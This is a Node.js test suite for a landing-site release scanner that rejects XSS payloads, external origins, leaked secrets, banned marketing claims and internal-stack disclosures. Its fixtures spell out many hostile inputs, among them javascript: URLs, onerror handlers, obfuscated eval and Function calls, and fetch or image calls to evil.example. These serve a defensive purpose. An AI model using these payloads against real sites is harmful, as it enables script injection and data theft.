import assert from 'node:assert/strict';
import { createHash } from 'node:crypto';
import { mkdtemp, mkdir, readFile, writeFile } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import path from 'node:path';
import test from 'node:test';
import { auditReleaseText, auditSourceText, checkRelease } from './release-check.mjs';

test('release check rejects undeclared files and internal markers', async () => {
  const root = await mkdtemp(path.join(tmpdir(), 'landing-release-'));
  await writeFile(path.join(root, 'landing.html'), '<!-- ' + '\x54\x4f\x44\x4f' + ' legal review -->');
  await writeFile(path.join(root, 'backup.zip'), 'x');
  await assert.rejects(() => checkRelease(root, ['landing.html']), /forbidden content|undeclared file|forbidden extension/);
});

test('release check accepts a minimal declared self-hosted site', async () => {
  const root = await mkdtemp(path.join(tmpdir(), 'landing-release-'));
  await mkdir(path.join(root, 'assets'));
  await writeFile(path.join(root, 'landing.html'), '<!doctype html><link rel="stylesheet" href="/assets/site.abc123.css"><main>Safe</main>');
  await writeFile(path.join(root, 'assets/site.abc123.css'), 'main{display:block}');
  await checkRelease(root, ['landing.html', 'assets/site.abc123.css']);
});

test('release check rejects unknown origins, source maps, and wildcard messaging', async () => {
  const root = await mkdtemp(path.join(tmpdir(), 'landing-release-'));
  await mkdir(path.join(root, 'assets'));
  await writeFile(path.join(root, 'landing.html'), '<script>parent.postMessage({ ready: true }, "*")</script><a href="//cdn.example.test/app.js">Open</a>');
  await writeFile(path.join(root, 'assets/site.abc123.css.map'), '{}');
  await assert.rejects(
    () => checkRelease(root, ['landing.html', 'assets/site.abc123.css.map']),
    /forbidden content|forbidden extension|undeclared external origin/,
  );
});

test('release check rejects URL userinfo and nested wildcard postMessage calls', async () => {
  const root = await mkdtemp(path.join(tmpdir(), 'landing-release-'));
  await writeFile(
    path.join(root, 'landing.html'),
    '<script>window.parent.postMessage({ ready: nested(call()) }, "*")</script><a href="https://neryth.com@evil.example/x">Open</a>',
  );
  await assert.rejects(
    () => checkRelease(root, ['landing.html']),
    /forbidden content|undeclared external origin/,
  );
});

test('release check rejects archive, backup, and editor suffixes', async () => {
  const suffixes = [
    '.map',
    '.zip',
    '.bak',
    '.backup',
    '.log',
    '.pem',
    '.key',
    '.tar',
    '.tar.gz',
    '.tgz',
    '.7z',
    '.rar',
    '.old',
    '.orig',
    '.tmp',
    '.swp',
    '.DS_Store',
  ];
  for (const suffix of suffixes) {
    const root = await mkdtemp(path.join(tmpdir(), 'landing-release-'));
    const file = `release${suffix}`;
    await writeFile(path.join(root, file), 'safe');
    await assert.rejects(() => checkRelease(root, [file]), /forbidden extension/);
  }
});

test('release check rejects bare and triple-slash unknown origins', async () => {
  const root = await mkdtemp(path.join(tmpdir(), 'landing-release-'));
  await writeFile(path.join(root, 'landing.html'), '<a href="//evil/x">Bare</a><a href="///evil.example/x">Triple</a><style>body{background:url(//cdn.example.test/x)}</style>');
  await assert.rejects(() => checkRelease(root, ['landing.html']), /undeclared external (?:origin|navigation)|external runtime origin|inline style/);
});

test('release check rejects any postMessage call, including template literals', async () => {
  const root = await mkdtemp(path.join(tmpdir(), 'landing-release-'));
  await writeFile(path.join(root, 'landing.html'), '<script>window.parent.postMessage(`ready`)</script>');
  await assert.rejects(() => checkRelease(root, ['landing.html']), /forbidden content/);
});

test('release check accepts the approved site, app, and schema origins', async () => {
  const root = await mkdtemp(path.join(tmpdir(), 'landing-release-'));
  await writeFile(
    path.join(root, 'landing.html'),
    '<a href="https://neryth.com/home">Site</a><a href="https://app.neryth.com/login">App</a><script type="application/ld+json">{"@id":"https://schema.org/WebPage"}</script><a href="//app.neryth.com/help">Help</a>',
  );
  await checkRelease(root, ['landing.html']);
});

test('release check ignores comment slashes that are not URL tokens', async () => {
  const root = await mkdtemp(path.join(tmpdir(), 'landing-release-'));
  await mkdir(path.join(root, 'assets'));
  await writeFile(path.join(root, 'landing.html'), '<script src="/assets/app.js"></script>');
  await writeFile(path.join(root, 'assets', 'app.js'), '// keep this local comment\nconst ready = true;\n');
  await checkRelease(root, ['landing.html', 'assets/app.js']);
});

test('release check rejects legal/security draft markers before publication', async () => {
  const root = await mkdtemp(path.join(tmpdir(), 'landing-release-'));
  await writeFile(path.join(root, 'security.html'), '<main>LEGAL DRAFT: pending reviewer approval</main>');
  await assert.rejects(() => checkRelease(root, ['security.html']), /forbidden content/);
});

test('release check rejects permanent-free, limitless, and Paddle-checkout public copy', async () => {
  for (const payload of [
    '<main>Free forever</main>',
    '<main>Sınırsız kullanıcı</main>',
    '<main>Lifetime plan</main>',
    '<a href="https://checkout.paddle.com/pay/test">Buy</a>',
  ]) {
    const root = await mkdtemp(path.join(tmpdir(), 'landing-release-'));
    await writeFile(path.join(root, 'pricing.html'), payload);
    await assert.rejects(() => checkRelease(root, ['pricing.html']), /forbidden content|undeclared external origin/);
  }
});

test('release check rejects executable injection and unsafe URL contexts', async () => {
  const payloads = [
    '<script>alert(1)</script>',
    '<script type="module">new Function("return 1")()</script>',
    '<main id="x"></main><script src="/app.js"></script><p>node.innerHTML = payload</p>',
    '<main><a href="javascript:alert(1)">Open</a></main>',
    '<main><img src="data:image/svg+xml,unsafe"></main>',
    '<a href="https://app.neryth.com/login" target="_blank">Open</a>',
    '<main style="color:red">Styled</main>',
    '<form><input name="email"></form>',
    '<iframe src="/tr/"></iframe>',
  ];
  for (const payload of payloads) {
    const root = await mkdtemp(path.join(tmpdir(), 'landing-release-'));
    await writeFile(path.join(root, 'landing.html'), payload);
    await assert.rejects(() => checkRelease(root, ['landing.html']), /inline executable|unsafe executable|unsafe URL|unsafe target|inline style|forbidden HTML element/);
  }
});

test('release check accepts target blank only with both isolation rel values', async () => {
  const root = await mkdtemp(path.join(tmpdir(), 'landing-release-'));
  await writeFile(path.join(root, 'landing.html'), '<a href="https://app.neryth.com/login" target="_blank" rel="noopener noreferrer">Open</a>');
  await checkRelease(root, ['landing.html']);
});

test('release check rejects external or downgraded runtime subresources', async () => {
  for (const source of [
    'https://app.neryth.com/app.js',
    'https://neryth.com:4444/app.js',
    'http://neryth.com/app.js',
    '//neryth.com/app.js',
  ]) {
    const root = await mkdtemp(path.join(tmpdir(), 'landing-release-'));
    await writeFile(path.join(root, 'landing.html'), `<script src="${source}"></script>`);
    await assert.rejects(() => checkRelease(root, ['landing.html']), /external runtime|undeclared external origin|unsafe external navigation/);
  }
});

test('release check rejects bilingual banned claims and private provenance leaks', async () => {
  const payloads = [
    'Full offline sync and audit-ready reporting.',
    'Never hallucinates and supports automatic technician assignment.',
    'Tam çevrimdışı eşitleme ve denetime hazır raporlama.',
    'Asla uydurmaz ve otomatik teknisyen atama yapar.',
    'TLS 1.3 AES-256 KMS EU-only Frankfurt 24/7 72-hour SOC ISO',
    'Neryth Yazılım A.Ş.',
    '/Users/operator/private GPT prompt provenance manifest',
    'OPENAI_API_KEY=unsafe-value',
  ];
  for (const payload of payloads) {
    const root = await mkdtemp(path.join(tmpdir(), 'landing-release-'));
    await writeFile(path.join(root, 'landing.html'), `<main>${payload}</main>`);
    await assert.rejects(() => checkRelease(root, ['landing.html']), /forbidden content/);
  }
});

test('release check rejects private review trees, masters, and unapproved PNG files', async () => {
  for (const file of ['private-legal/review.html', 'private_legal/review.html', 'masters/home-hero.jpg', 'media/home-hero.png']) {
    const root = await mkdtemp(path.join(tmpdir(), 'landing-release-'));
    await mkdir(path.dirname(path.join(root, file)), { recursive: true });
    await writeFile(path.join(root, file), 'safe');
    await assert.rejects(() => checkRelease(root, [file]), /forbidden private path|forbidden public PNG|forbidden landing public binary path/i);
  }
});

test('release check enforces the exact public artifact extension and rejects all dotfiles', async () => {
  for (const file of [
    '.env', '.generated-by-neryth-landing', 'secret.env', 'secret.bin', 'hero.tiff', 'hero.bmp', 'hero.psd',
    'secret.sqlite', 'credentials.yml', 'claims.md', 'backup.sql', 'review.pdf',
  ]) {
    const root = await mkdtemp(path.join(tmpdir(), 'landing-release-'));
    await writeFile(path.join(root, file), 'TOKEN=unsafe-secret-value');
    await assert.rejects(() => checkRelease(root, [file]), /forbidden (?:extension|landing dotfile)/i);
  }
  const root = await mkdtemp(path.join(tmpdir(), 'landing-release-'));
  await mkdir(path.join(root, '.hidden'));
  await assert.rejects(() => checkRelease(root, []), /forbidden landing dotfile directory/i);
});

test('release check permits only the standard security contact inside .well-known', async () => {
  const approvedRoot = await mkdtemp(path.join(tmpdir(), 'landing-release-'));
  await mkdir(path.join(approvedRoot, '.well-known'));
  const approved = '.well-known/security.txt';
  await writeFile(path.join(approvedRoot, approved), 'Contact: mailto:support.neryth@gmail.com\nCanonical: https://neryth.com/.well-known/security.txt\nExpires: 2027-07-01T00:00:00Z\nPreferred-Languages: tr, en\n');
  await checkRelease(approvedRoot, [approved]);

  for (const file of ['.well-known/credentials.txt', '.well-known/.env', '.well-known/nested/security.txt']) {
    const root = await mkdtemp(path.join(tmpdir(), 'landing-release-'));
    await mkdir(path.dirname(path.join(root, file)), { recursive: true });
    await writeFile(path.join(root, file), 'safe');
    await assert.rejects(() => checkRelease(root, [file]), /forbidden landing dotfile/i);
  }
});

test('release scanner permits required storage and processor disclosures only on their legal routes', () => {
  assert.doesNotThrow(() => auditReleaseText(
    '<main>localStorage, sessionStorage and indexedDB are listed for transparency.</main>',
    'en/cookies/index.html',
  ));
  assert.doesNotThrow(() => auditReleaseText(
    '<main>API scope and subprocessors are explained in this notice.</main>',
    'en/privacy/index.html',
  ));
  assert.throws(() => auditReleaseText('<main>localStorage disclosure</main>', 'index.html'), /forbidden content/);
  assert.throws(() => auditReleaseText('<main>subprocessors and API</main>', 'index.html'), /forbidden content/);
});

test('release check rejects arbitrary binary paths despite an allowed extension', async () => {
  for (const file of ['secret.jpg', 'assets/secret.webp', 'assets/secret.woff2']) {
    const root = await mkdtemp(path.join(tmpdir(), 'landing-release-'));
    await mkdir(path.dirname(path.join(root, file)), { recursive: true });
    await writeFile(path.join(root, file), 'OPENAI_API_KEY=unsafe-value');
    await assert.rejects(() => checkRelease(root, [file]), /forbidden landing public binary path/i);
  }
});

test('release check validates bytes and content hashes at approved binary paths', async () => {
  const file = 'assets/hero.deadbeef00.jpg';
  const root = await mkdtemp(path.join(tmpdir(), 'landing-release-'));
  await mkdir(path.dirname(path.join(root, file)), { recursive: true });
  await writeFile(path.join(root, file), 'OPENAI_API_KEY=unsafe-value');
  await assert.rejects(() => checkRelease(root, [file]), /binary secret|invalid.*image|hash mismatch/i);
});

test('release check accepts only the exact approved JPEG bytes when an ICC profile is present', async () => {
  const source = path.join(process.cwd(), 'scripts/landing/v61-source/assets/img/hero.jpg');
  const original = await readFile(source);
  const originalHash = createHash('sha256').update(original).digest('hex');
  const root = await mkdtemp(path.join(tmpdir(), 'landing-release-approved-image-'));
  await mkdir(path.join(root, 'assets'));
  const approvedFile = `assets/hero.${originalHash.slice(0, 10)}.jpg`;
  await writeFile(path.join(root, approvedFile), original);
  await checkRelease(root, [approvedFile]);

  const mutated = Buffer.from(original);
  mutated[mutated.length - 10] ^= 1;
  const mutatedHash = createHash('sha256').update(mutated).digest('hex');
  const mutatedFile = `assets/hero.${mutatedHash.slice(0, 10)}.jpg`;
  await writeFile(path.join(root, mutatedFile), mutated);
  await assert.rejects(() => checkRelease(root, [approvedFile, mutatedFile]), /metadata-bearing image|invalid.*image/i);
});

test('release scanner normalizes HTML entities, controls, and quoted or unquoted attributes', () => {
  const payloads = [
    '<a href=javascript:alert(1)>Open</a>',
    '<img src=data:image/svg+xml,unsafe>',
    '<a href=https://app.neryth.com/login target=_blank>Open</a>',
    '<script src=https://app.neryth.com/app.js></script>',
    '<a href="java&#x73;cript:alert(1)">Open</a>',
    '<a href="java\nscript:alert(1)">Open</a>',
    '<img src="&#104;&#116;&#116;&#112;&#115;&#58;&#47;&#47;evil.example/x">',
    '<img src="https:\\\\evil.example\\x">',
    '<img onerror="alert(1)" src=/assets/fallback.jpg>',
    '<svg onload="alert(1)"></svg>',
    '<svg><image xlink:href="https://evil.example/x.jpg"></image></svg>',
    '<p style=color:red>Unsafe</p>',
    '<button formaction=https://evil.example/>Send</button>',
    '<video poster=https://evil.example/poster.jpg></video>',
    '<object data=https://evil.example/file></object>',
    '<meta http-equiv=refresh content="0;url=https://app.neryth.com/login">',
    '<script type="module" type="application/ld+json">{"safe":true}</script>',
    '<img title=">" src=/x onerror=alert(1)>',
    '<a title=">" href=javascript:alert(1)>Open</a>',
    '<link rel="canonical stylesheet" href="https://neryth.com/x.css">',
  ];
  for (const [index, payload] of payloads.entries()) {
    assert.throws(() => auditReleaseText(payload, `payload-${index}.html`), /unsafe|external|event|style|network|forbidden|duplicate|inline/i);
  }
});

test('release scanner rejects CSS imports, dynamic code APIs, source maps, and console variants', () => {
  const payloads = [
    ['unsafe.css', '@import "https://app.neryth.com/x.css";'],
    ['unsafe.css', 'main{background:url(https:\\2f\\2f evil.example/x.png)}'],
    ['unsafe.css', 'main{background-image:image-set("https:\\2f\\2f evil.example/x.png" 1x)}'],
    ['unsafe.js', 'document["createElement"]("script")'],
    ['unsafe.js', 'document[createElement](script)'],
    ['unsafe.js', 'node["innerHTML"] = payload'],
    ['unsafe.js', 'node[innerHTML] = payload'],
    ['unsafe.js', 'eval?.("unsafe")'],
    ['unsafe.js', 'import(variable)'],
    ['unsafe.js', 'fetch("https:" + "/" + "/evil.example")'],
    ['unsafe.js', 'new XMLHttpRequest()'],
    ['unsafe.js', 'navigator.sendBeacon("/collect")'],
    ['unsafe.js', 'new Image().src = "/pixel"'],
    ['unsafe.js', 'link.href = "https:" + "/" + "/app.neryth.com/x.css"'],
    ['unsafe.js', 'node.setAttribute("src", "/dynamic.js")'],
    ['unsafe.js', 'location = "https:" + "/" + "/evil.example"'],
    ['unsafe.js', 'location.assign(variable)'],
    ['unsafe.js', 'location.replace(variable)'],
    ['unsafe.js', 'window.open(variable)'],
    ['unsafe.js', "globalThis['fe'+'tch']('/collect')"],
    ['unsafe.js', 'const execute = eval; execute("unsafe")'],
    ['unsafe.js', "setTimeout('alert(1)', 0)"],
    ['unsafe.js', "import 'https://neryth.com/x.js'"],
    ['unsafe.js', 'import "h\\x74tps://evil.example/x.js"'],
    ['unsafe.js', "document.body.setAttribute('on'+'click', 'alert(1)')"],
    ['unsafe.js', "Reflect.construct(globalThis['Fun'+'ction'], ['alert(1)'])"],
    ['unsafe.js', "(()=>{}).constructor('alert(1)')()"],
    ['unsafe.js', 'node.outerHTML = payload'],
    ['unsafe.js', 'frame.srcdoc = payload'],
    ['unsafe.js', "new DOMParser().parseFromString(payload, 'text/html')"],
    ['unsafe.js', "range.createContextualFragment('<img onerror=alert(1)>')"],
    ['unsafe.js', 'node.setHTMLUnsafe(payload)'],
    ['unsafe.js', "navigator.serviceWorker.register('/sw.js')"],
    ['unsafe.js', 'console["warn"]("debug")'],
    ['unsafe.js', '/*# sourceMappingURL=unsafe.js.map */'],
  ];
  for (const [file, payload] of payloads) {
    assert.throws(() => auditReleaseText(payload, file), /CSS import|unsafe|external runtime|debug|source-map/i);
  }
});

test('release scanner rejects normalized claims, local paths, tokens, and encrypted keys', () => {
  const payloads = [
    'Tam çevrim dışı senkronizasyon',
    'audit-<span>ready</span>',
    'a&#117;dit-ready',
    `audit-\u200bready`,
    'Neryth Yazılım A.&#350;.',
    '/tmp/neryth/private.txt',
    '/private/var/folders/secret.txt',
    'TOKEN=generic-secret-value',
    'BEGIN ENCRYPTED PRIVATE KEY',
  ];
  for (const [index, payload] of payloads.entries()) {
    assert.throws(() => auditReleaseText(payload, `claim-${index}.html`), /forbidden content/i);
  }
});

const forbiddenPublicCopyCases = [
  ['English demo label', '<main>Request a demo</main>'],
  ['Turkish demo inflection', '<main>Demodan önce görüşelim</main>'],
  ['Turkish demo location inflection', '<main>Demoda görüşelim</main>'],
  ['Turkish demo plural inflection', '<main>Demolarımız hazır</main>'],
  ['Turkish demo possessive inflection', '<main>Demomuz hazır</main>'],
  ['Turkish demo possessive location chain', '<main>Demomuzda inceleyin</main>'],
  ['Turkish demo accusative inflection', '<main>Demomuzu değerlendirin</main>'],
  ['Turkish demo dative inflection', '<main>Demomuza katılın</main>'],
  ['Turkish demo plural accusative inflection', '<main>Demolarımızı değerlendirin</main>'],
  ['Turkish demo plural possessive location chain', '<main>Demolarımızda inceleyin</main>'],
  ['Turkish demo connective inflection', '<main>Demoyla başlayın</main>'],
  ['English synthetic label', '<main>Synthetic data</main>'],
  ['English synthetic adverb', '<main>Synthetically generated record</main>'],
  ['Turkish sentetik label', '<main>Sentetik veri</main>'],
  ['Turkic uppercase dotted-I sentetik label', '<main>SENTETİK VERİ</main>'],
  ['Turkic uppercase dotted-I entity sentetik label', '<main>SENTET&Idot;K VERİ</main>'],
  ['Turkish sentetik plural', '<main>Sentetikler hazır</main>'],
  ['Turkish sentetik noun', '<main>Sentetiklik değerlendirmesi</main>'],
  ['Turkish sentetik accusative noun', '<main>Sentetikliği değerlendirin</main>'],
  ['Turkic uppercase dotted-I sentetik inflection', '<main>SENTETİKLİĞİ değerlendirin</main>'],
  ['Turkish sentetik dative noun', '<main>Sentetikliğe yaklaşın</main>'],
  ['Turkish sentetik genitive noun', '<main>Sentetikliğin etkisi</main>'],
  ['Turkish sentetik connective noun', '<main>Sentetiklikle karşılaştırın</main>'],
  ['Turkish sentetik ablative noun', '<main>Sentetiklikten kaçının</main>'],
  ['Turkish temsili label', '<main>Temsili kayıt</main>'],
  ['English illustrative label', '<main>Illustrative record</main>'],
  ['English sample-data label', '<main>Sample record</main>'],
  ['English hyphenated sample-data label', '<main>Sample-data label</main>'],
  ['Turkish sample-data label', '<main>Örnek kayıt</main>'],
  ['Turkish hyphenated sample-data label', '<main>Örnek-veri etiketi</main>'],
  ['RBAC disclosure', '<main>RBAC permissions</main>'],
  ['provider disclosure', '<main>OpenAI assistant</main>'],
  ['model disclosure', '<main>GPT, LLM and RAG</main>'],
  ['spaced provider disclosure', '<main>Open AI assistant</main>'],
  ['hyphenated provider disclosure', '<main>Open-AI assistant</main>'],
  ['dotted provider disclosure', '<main>Open.AI assistant</main>'],
  ['slashed provider disclosure', '<main>Open/AI assistant</main>'],
  ['middle-dot provider disclosure', '<main>Open·AI assistant</main>'],
  ['spaced model disclosure', '<main>R A G assistant</main>'],
  ['hyphenated model disclosure', '<main>R-A-G assistant</main>'],
  ['slashed model disclosure', '<main>R/A/G assistant</main>'],
  ['middle-dot model disclosure', '<main>R·A·G assistant</main>'],
  ['dotted model disclosure', '<main>R.A.G. pipeline</main>'],
  ['database disclosure', '<main>pgvector with Prisma</main>'],
  ['queue disclosure', '<main>Redis and BullMQ</main>'],
  ['token disclosure', '<main>JWT authentication</main>'],
  ['integration disclosure', '<main>API and webhook access</main>'],
  ['processor disclosure', '<main>Subprocessor list</main>'],
  ['Turkish processor disclosure', '<main>Alt işleyen listesi</main>'],
  ['multi-tenant disclosure', '<main>Multi-tenant architecture</main>'],
  ['tenant-isolation disclosure', '<main>Tenant isolation</main>'],
  ['exact English sector count', '<main>Built for 11 sectors</main>'],
  ['hyphenated singular English sector count', '<main>Built for 11-sector coverage</main>'],
  ['qualified English sector count', '<main>Built for 11 supported sectors</main>'],
  ['operational English sector count', '<main>Built for 11 operational sectors</main>'],
  ['two-qualifier English sector count', '<main>Built for 11 supported operational sectors</main>'],
  ['configurable English sector count', '<main>Built for 11 configurable sectors</main>'],
  ['worded English sector count', '<main>Built for eleven sectors</main>'],
  ['exact Turkish sector count', '<main>11 sektör için</main>'],
  ['qualified Turkish sector count', '<main>11 farklı sektör için</main>'],
  ['worded Turkish sector count', '<main>On bir sektör için</main>'],
  ['exact English role count', '<main>Supports 6 roles</main>'],
  ['hyphenated singular English role count', '<main>Supports 6-role access</main>'],
  ['worded English role count', '<main>Supports six roles</main>'],
  ['qualified English role count', '<main>Supports 6 operational roles</main>'],
  ['two-qualifier English role count', '<main>Supports six supported operational roles</main>'],
  ['configurable English role count', '<main>Supports 6 configurable roles</main>'],
  ['exact Turkish role count', '<main>6 rol bulunur</main>'],
  ['worded Turkish role count', '<main>Altı rol bulunur</main>'],
  ['qualified Turkish role count', '<main>Altı farklı rol bulunur</main>'],
  ['manual-excerpt disclosure', '<main>Relevant manual excerpt</main>'],
  ['Turkish manual-excerpt disclosure', '<main>Kılavuz parçaları</main>'],
  ['em-dash prose', '<main>Bakım — tek yerde</main>'],
  ['unspaced em-dash prose', '<main>Bakım—tek yerde</main>'],
  ['en-dash prose', '<main>Maintenance – one place</main>'],
  ['unspaced en-dash prose', '<main>Maintenance–one place</main>'],
  ['ASCII prose dash', '<main>Maintenance - one place</main>'],
  ['entity-obfuscated label', '<main>Syn&#x74;hetic data</main>'],
  ['soft-hyphen entity-obfuscated label', '<main>Syn&shy;thetic data</main>'],
  ['numeric soft-hyphen-obfuscated label', '<main>Syn&#173;thetic data</main>'],
  ['control-obfuscated architecture term', '<main>R\u200bAG assistant</main>'],
  ['combining-grapheme-obfuscated architecture term', '<main>R&#x034F;AG assistant</main>'],
  ['isolate-obfuscated architecture term', '<main>R&#x2066;AG assistant</main>'],
  ['named zero-width-space-obfuscated architecture term', '<main>R&ZeroWidthSpace;AG assistant</main>'],
  ['named invisible-times-obfuscated architecture term', '<main>R&InvisibleTimes;AG assistant</main>'],
  ['comment-separated architecture term', '<main>R<!-- hidden -->AG assistant</main>'],
  ['template-separated architecture term', '<main>R<template>hidden</template>AG assistant</main>'],
  ['script-separated architecture term', '<main>R<script type="application/ld+json">{"safe":true}</script>AG assistant</main>'],
  ['style-separated architecture term', '<main>R<style>.hidden{display:none}</style>AG assistant</main>'],
  ['block-split architecture term', '<div>Open</div><div>AI</div>'],
  ['block-split count disclosure', '<div>11</div><div>sectors</div>'],
  ['noscript disclosure', '<noscript>Manual<span>excerpt</span></noscript>'],
  ['number-suffixed identifier', '<main id="demo2">Preview</main>'],
  ['mixed-case camel identifier', '<main id="DeMoRequest">Preview</main>'],
  ['tag-separated disclosure', '<main>Manual <span>excerpt</span></main>'],
];

for (const [name, payload] of forbiddenPublicCopyCases) {
  test(`release scanner rejects public copy disclosure: ${name}`, () => {
    assert.throws(() => auditReleaseText(payload, 'public-copy.html'), /forbidden content/);
  });
}

test('release scanner removes named HTML invisible characters before copy matching', () => {
  const entityNames = [
    'ZeroWidthSpace',
    'NegativeVeryThinSpace',
    'NegativeThinSpace',
    'NegativeMediumSpace',
    'NegativeThickSpace',
    'zwnj',
    'zwj',
    'lrm',
    'rlm',
    'NoBreak',
    'ApplyFunction',
    'af',
    'InvisibleTimes',
    'it',
    'InvisibleComma',
    'ic',
  ];
  for (const entity of entityNames) {
    assert.throws(() => auditReleaseText(`<main>R&${entity};AG assistant</main>`, 'public-copy.html'), /forbidden content/, entity);
  }
});

test('release scanner canonicalizes named HTML whitespace inside spaced architecture terms', () => {
  const entityNames = [
    'ThinSpace',
    'VeryThinSpace',
    'hairsp',
    'MediumSpace',
    'ThickSpace',
    'emsp',
    'ensp',
    'emsp13',
    'emsp14',
    'numsp',
    'puncsp',
    'thinsp',
  ];
  for (const entity of entityNames) {
    assert.throws(
      () => auditReleaseText(`<main>R&${entity};A&${entity};G assistant</main>`, 'public-copy.html'),
      /forbidden content/,
      entity,
    );
  }
});

test('public copy policy stays scoped to HTML prose and bounded terms', () => {
  assert.doesNotThrow(() => auditReleaseText('<main>Paragraphs, fragments and sample collection schedules.</main>', 'safe.html'));
  assert.doesNotThrow(() => auditReleaseText('<main>Coverage for 2025 - 2026</main><a href="/feature-guides/product-tour/">Read</a>', 'safe.html'));
  assert.doesNotThrow(() => auditReleaseText('<main>Coverage for 2025–2026</main>', 'safe.html'));
  assert.doesNotThrow(() => auditReleaseText('<main>Safe</main><!-- Maintenance — one place -->', 'safe.html'));
  assert.doesNotThrow(() => auditReleaseText('<a href="/maintenance—operations/">Read</a>', 'safe.html'));
  assert.doesNotThrow(() => auditReleaseText('<script type="application/ld+json">{"range":"2025–2026"}</script>', 'safe.html'));
  assert.doesNotThrow(() => auditReleaseText('<main>Democracy and demographic research.</main>', 'safe.html'));
  assert.doesNotThrow(() => auditReleaseText('<main>Sentetikasyon yaklaşımı.</main>', 'safe.html'));
  assert.doesNotThrow(() => auditReleaseText('<main>Open air, paragraphs and fragments.</main>', 'safe.html'));
  assert.doesNotThrow(() => auditReleaseText('<main>Keep communication open. AI guidance is optional.</main>', 'safe.html'));
  assert.doesNotThrow(() => auditReleaseText('<main>11 assets across sectors and 6 technicians with roles.</main>', 'safe.html'));
  assert.doesNotThrow(() => auditReleaseText('const DEMOCRACY = true; const DEMOGRAPHIC = true;', 'safe.js'));
  assert.doesNotThrow(() => auditReleaseText('main { --content-gap: 1rem; margin: calc(2rem - 1px); }', 'safe.css'));
  assert.doesNotThrow(() => auditReleaseText('const API = client; const range = end - start;', 'safe.js'));
});

test('public copy policy permits bounded non-marketing demo stem families', () => {
  for (const term of [
    'demonstrate',
    'demonstrated',
    'demonstration',
    'demonstrations',
    'demographic',
    'demographics',
    'democratic',
    'democratically',
    'demolition',
    'demolitions',
    'demote',
    'demoted',
    'sentetikasyon',
    'sentetikasyonun',
  ]) {
    assert.doesNotThrow(() => auditReleaseText(`<main>${term}</main>`, 'safe.html'), term);
  }
});

test('public copy policy rejects demo and synthetic identifiers in text assets', () => {
  for (const [file, payload] of [
    ['site.css', '.demo-panel { display: block; }'],
    ['site.js', 'const synthetic_state = true;'],
    ['site.js', 'const demoRequest = true;'],
    ['site.js', 'const syntheticData = true;'],
    ['site.js', 'const statusSentetik = true;'],
    ['site.css', '.\\64 emo-panel { display: block; }'],
    ['site.js', 'const d\\u0065moRequest = true;'],
    ['site.js', 'const demoURL = true;'],
    ['site.js', 'const demoID = true;'],
    ['site.js', 'const syntheticAPI = true;'],
    ['site.js', 'const statusSentetikID = true;'],
    ['site.js', 'const DEMOURL = true;'],
    ['site.js', 'const statusDEMOID = true;'],
    ['site.js', 'const SYNTHETICAPI = true;'],
    ['site.js', 'const SENTETIKID = true;'],
    ['site.js', 'const SENTETİKID = true;'],
    ['site.js', 'const DEMORequest = true;'],
    ['site.js', 'const statusDEMORequest = true;'],
    ['site.js', 'const SYNTHETICRecord = true;'],
    ['site.js', 'const statusSENTETIKPanel = true;'],
    ['site.svg', '<svg><g id="sentetik-veri"></g></svg>'],
  ]) {
    assert.throws(() => auditReleaseText(payload, file), /forbidden content/);
  }
});

test('public copy policy has separate fail-closed public and authoring entrypoints', () => {
  const payload = '<main>Request a demo</main>';
  assert.throws(() => auditReleaseText(payload, 'v61-source/pages/spoofed.html'), /forbidden content/);
  assert.throws(() => auditReleaseText(payload, 'public.html', { publicCopy: false }), /forbidden content/);
  assert.doesNotThrow(() => auditSourceText(payload, 'v61-source/pages/authoring.html'));
  assert.doesNotThrow(() => auditSourceText(payload, 'templates/v61-layout.mjs'));
  assert.throws(() => auditSourceText(payload, 'public.html'), /forbidden.*source.*path/i);
  assert.throws(() => auditSourceText(payload, 'templates/layout.mjs'), /forbidden.*source.*path/i);
  assert.throws(() => auditSourceText(payload, 'v61-source/../public.html'), /forbidden.*source.*path/i);
  assert.throws(
    () => auditSourceText('<script>eval("unsafe")</script>', 'v61-source/pages/authoring.html'),
    /inline executable|unsafe executable|forbidden content/,
  );
  assert.throws(
    () => auditSourceText('<main>JWT_SECRET=unsafe-secret-value</main>', 'v61-source/pages/authoring.html'),
    /forbidden content/,
  );
});

test('release scanner accepts entity-separated safe rel values', () => {
  assert.doesNotThrow(() => auditReleaseText(
    '<a href=https://app.neryth.com/login target=_blank rel="noopener&#32;noreferrer">Open</a>',
    'safe.html',
  ));
});

test('release scanner keeps escaped markup and ordinary identifiers inert', () => {
  assert.doesNotThrow(() => auditReleaseText('<p>Document literal &lt;script&gt; safely</p>', 'safe.html'));
  assert.doesNotThrow(() => auditReleaseText('const token = value;', 'safe.js'));
});
